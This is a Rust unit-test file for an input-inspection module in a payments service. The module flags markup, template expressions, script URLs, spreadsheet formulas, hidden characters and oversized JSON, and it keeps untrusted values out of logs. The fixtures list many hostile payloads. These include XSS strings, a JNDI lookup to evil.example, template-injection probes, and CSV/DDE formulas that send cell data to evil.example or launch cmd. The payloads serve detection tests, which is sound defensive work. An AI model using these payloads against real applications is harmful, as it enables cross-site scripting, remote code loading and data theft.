use hyperswitch_masking::Secret;
use serde_json::{json, Value};
use strum::IntoEnumIterator;

use super::{
    consts,
    inspection::Inspection,
    policy::{Input, RefusedInput},
    IntoUntrustedInner, Rule, UntrustedJson, UntrustedText,
};

fn rules_in(value: &Value) -> Vec<Rule> {
    Inspection::of_json(value).into_iter().collect()
}

fn rules_in_text(text: &str) -> Vec<Rule> {
    Inspection::of_text(text).into_iter().collect()
}

fn rules_for(text: &str) -> Vec<Rule> {
    rules_in(&json!(text))
}

#[test]
fn markup_is_found_in_any_encoding() {
    for value in [
        "<script>alert(1)</script>",
        "<SCRIPT src=//evil.example>",
        "<img src=x onerror=alert(1)",
        "<svg/onload=alert(1)>",
        "</title>",
        "<!--",
        "<b>bold</b>",
        "hello <script",
        "\" onmouseover=alert(1) x=\"",
        "%3Cscript%3E",
        "%253Cscript%253E",
        "&lt;script&gt;",
        "&#x3C;script>",
        "\\u003cscript\\u003e",
        "\u{FF1C}script\u{FF1E}",
        "<scr\u{200B}ipt>",
    ] {
        assert!(rules_for(value).contains(&Rule::Markup), "missed {value:?}");
    }
}

#[test]
fn templates_are_found() {
    for value in [
        "${jndi:ldap://evil.example/a}",
        "{{7*7}}",
        "#{7*7}",
        "{% import os %}",
        "<%= 7*7 %>",
        "%24%7Bjndi:x}",
        "$\u{200B}{x}",
    ] {
        assert!(
            rules_for(value).contains(&Rule::Template),
            "missed {value:?}"
        );
    }
}

#[test]
fn script_urls_are_found() {
    for value in [
        "javascript:alert(1)",
        " JaVaScRiPt:alert(1)",
        "java\nscript:alert(1)",
        "\u{1}javascript:alert(1)",
        "&#106;avascript:alert(1)",
        "javascript:location='//evil.example'",
        "data:text/html,x",
        "data: text/html;charset=utf-8,x",
        "data:image/svg+xml;base64,PHN2Zz4=",
        "data:text/xml;base64,PHg+",
        "data:application/xml,x",
    ] {
        assert!(
            rules_for(value).contains(&Rule::ScriptUrl),
            "missed {value:?}"
        );
    }
}

#[test]
fn formulas_are_found() {
    for value in [
        "=HYPERLINK(\"http://evil.example?x=\"&A1,\"Invoice\")",
        "= HYPERLINK (\"http://evil.example\")",
        "=1+webservice(A1)",
        "=_xlfn.WEBSERVICE(A1)",
        "\t=SUM(A1)",
        "@SUM(1+1)*cmd|' /C calc'!A0",
        "+IMPORTXML(A1,A2)",
        "-2+3+cmd|' /C calc'!A0",
        "=cmd|'/C calc'!A0",
        "%3DHYPERLINK(A1)",
        "\u{FF1D}HYPERLINK(A1)",
    ] {
        assert_eq!(rules_for(value), [Rule::Formula], "missed {value:?}");
    }
    assert_eq!(rules_in(&json!({"=HYPERLINK(A1)": "x"})), [Rule::Formula]);
}

#[test]
fn hidden_characters_are_found() {
    assert_eq!(rules_for("a\0b"), [Rule::ControlCharacter]);
    assert_eq!(rules_for("a\u{1b}[31m"), [Rule::ControlCharacter]);
    assert_eq!(rules_for("a\u{202E}b"), [Rule::BidiCharacter]);

    for value in [
        "a%00b",
        "a%2500b",
        "a\\x00b",
        "a\\u0000b",
        "a\\0b",
        "a&#00;b",
    ] {
        assert_eq!(rules_for(value), [Rule::ControlCharacter], "{value:?}");
    }
    for value in ["a%E2%80%AEb", "a\\u202eb", "a&#x202E;b"] {
        assert_eq!(rules_for(value), [Rule::BidiCharacter], "{value:?}");
    }
    for value in ["<\\0script>", "<scr%00ipt>", "<s\\x00cript>"] {
        assert!(rules_for(value).contains(&Rule::Markup), "missed {value:?}");
    }
}

#[test]
fn ordinary_text_is_accepted() {
    for value in [
        "",
        "O'Brien",
        "SELECT shoes; -- best offers",
        "Customer's or merchant's choice",
        "the 'red' or 'blue' one",
        "either 'cash' or card -- customer's choice",
        "She said \"ok\" -- then left",
        "5 or 6 pairs, 2 and 3 in blue",
        "version = 2.1.0 and deviceChannel = 02",
        "`redsys` and `fiuu` (#11740)",
        "'basic' and 'pro' plans (#42)",
        "Wrong size; select a larger one",
        "Arrived late; update the customer",
        "Done; create user account",
        "Credit union select account",
        "Order #1 of 'gold' tier",
        "Sleep (8 hours) mattress",
        "2 pairs of shoes (blue); deliver by 5pm",
        "Don't ship before 5 = too early",
        "=1+1",
        "=> see note (a)",
        "== Delivery (express) ==",
        "-5",
        "+91 98765 43210",
        "+1(555)123-4567",
        "@john (manager)",
        "- customer changed mind (twice)",
        "- 2 item(s) damaged | refund!",
        "SUM(A1)",
        "Tom & Jerry <3",
        "5 < 6 and 7 > 6",
        "Jo Doe <jo.doe@example.com>",
        "100% cotton, 50%off",
        "Nguyễn Thị Ánh",
        "می\u{200C}خواهم",
        "👨\u{200D}👩\u{200D}👧",
        "line one\r\nline two\tend",
        "C:\\users\\xavier",
        "C:\\01_orders\\2026",
        "tiers: 5%10%15%",
        "{\"order\":{\"id\":1}}",
        "2026-12-16T10:30:00Z",
        "JavaScript: The Good Parts",
        "data: 12 items",
        "https://shop.example/return?a=b&c=%20d",
        "myapp://payment/done",
        "data:image/png;base64,iVBORw0KGgo=",
    ] {
        assert_eq!(rules_for(value), [], "flagged {value:?}");
    }
}

#[test]
fn keys_and_nested_values_are_checked() {
    for value in [
        json!({"<script>": "x"}),
        json!({"order": {"items": [{"name": "fine"}, {"name": "<script>"}]}}),
        json!(["fine", ["<script>"]]),
    ] {
        assert_eq!(rules_in(&value), [Rule::Markup], "missed {value}");
    }
    assert_eq!(
        rules_in(&json!({"amount": 1, "fee": 1.5, "ok": true, "none": null})),
        []
    );
}

#[test]
fn structure_is_limited() {
    let nested = |depth| (0..depth).fold(json!(1), |inner, _| json!([inner]));
    assert_eq!(rules_in(&nested(consts::MAX_JSON_DEPTH)), []);
    assert_eq!(
        rules_in(&nested(consts::MAX_JSON_DEPTH + 1)),
        [Rule::Structure]
    );

    // The array itself is an entry too.
    assert_eq!(rules_in(&json!(vec![1; consts::MAX_JSON_ENTRIES - 1])), []);
    assert_eq!(
        rules_in(&json!(vec![1; consts::MAX_JSON_ENTRIES])),
        [Rule::Structure]
    );
}

#[test]
fn only_enforced_rules_refuse() {
    for (enforced_rules, expected) in [
        (vec![], Ok(())),
        (vec![Rule::Template], Ok(())),
        (vec![Rule::Markup], Err(RefusedInput(Rule::Markup))),
        (
            vec![Rule::Markup, Rule::ControlCharacter],
            Err(RefusedInput(Rule::ControlCharacter)),
        ),
    ] {
        let enforced_rules = enforced_rules.into_iter().collect();
        assert_eq!(
            Input::Text("a\0<b>").check_against(&enforced_rules),
            expected
        );
        assert_eq!(
            Input::Json(&json!(["a\0<b>"])).check_against(&enforced_rules),
            expected
        );
    }
    assert_eq!(
        RefusedInput(Rule::ControlCharacter).to_string(),
        "value must not contain control characters"
    );
}

#[test]
fn stored_and_connector_values_are_never_refused() {
    let value = json!({"note": "<script>"});
    assert_eq!(
        UntrustedJson::from_stored(value.clone()).into_untrusted_inner(),
        value
    );
    assert_eq!(
        UntrustedJson::from_connector(value.clone()).into_untrusted_inner(),
        value
    );
    assert_eq!(
        UntrustedText::from_stored("<script>".to_string()).into_untrusted_inner(),
        "<script>"
    );
}

#[test]
fn values_pass_through_unchanged_but_are_never_printed() {
    let text = r#"{"note":"O'Brien <b>","tags":["a",1,null]}"#;
    let json: UntrustedJson = serde_json::from_str(text).unwrap();
    assert!(!format!("{json:?}").contains("Brien"));
    assert_eq!(serde_json::to_string(&json).unwrap(), text);

    let original: Value = serde_json::from_str(text).unwrap();
    let secret = Some(Secret::<_>::new(json));
    let masked = hyperswitch_masking::masked_serialize(&secret).unwrap();
    assert!(!masked.to_string().contains("Brien"));
    assert_eq!(secret.into_untrusted_inner(), Some(Secret::new(original)));
}

#[test]
fn rule_names_match_configuration() {
    for rule in Rule::iter() {
        assert_eq!(rule.to_string().parse(), Ok(rule));
    }
    assert_eq!("control_character".parse(), Ok(Rule::ControlCharacter));
}

#[test]
fn text_is_checked_and_never_printed() {
    let text: UntrustedText = serde_json::from_value(json!("O'Brien <b>")).unwrap();
    assert!(!format!("{text:?}").contains("Brien"));
    assert_eq!(serde_json::to_value(&text).unwrap(), json!("O'Brien <b>"));
    assert_eq!(text.into_untrusted_inner(), "O'Brien <b>");

    assert_eq!(rules_in_text("<script>"), [Rule::Markup]);
    assert!(serde_json::from_value::<UntrustedText>(json!(1)).is_err());
}

#[test]
fn text_keeps_the_limits_of_the_type_it_is_stored_as() {
    /// Text that must not be empty.
    #[derive(Debug, serde::Deserialize)]
    #[serde(try_from = "String")]
    struct NonEmpty(#[allow(dead_code, reason = "only parsed")] String);

    impl TryFrom<String> for NonEmpty {
        type Error = &'static str;
        fn try_from(text: String) -> Result<Self, Self::Error> {
            if text.is_empty() {
                Err("empty")
            } else {
                Ok(Self(text))
            }
        }
    }

    /// A newtype struct around it, like `Description(LengthString)`.
    #[derive(Debug, serde::Deserialize)]
    struct Stored(#[allow(dead_code, reason = "only parsed")] NonEmpty);

    type Text = UntrustedText<Stored>;
    assert!(serde_json::from_value::<Text>(json!("Shoes")).is_ok());
    assert!(serde_json::from_value::<Text>(json!("")).is_err());
}

#[test]
fn optional_fields_can_be_absent_null_or_present() {
    #[derive(serde::Deserialize)]
    struct Request {
        reason: Option<UntrustedText>,
        metadata: Option<UntrustedJson>,
    }
    for value in [json!({}), json!({"reason": null, "metadata": null})] {
        let request: Request = serde_json::from_value(value).unwrap();
        assert_eq!((request.reason, request.metadata), (None, None));
    }
    let request: Request =
        serde_json::from_value(json!({"reason": "late", "metadata": {"name": "Shoes"}})).unwrap();
    assert_eq!(
        request.reason.into_untrusted_inner().as_deref(),
        Some("late")
    );
    assert_eq!(
        request.metadata.into_untrusted_inner(),
        Some(json!({"name": "Shoes"}))
    );
}
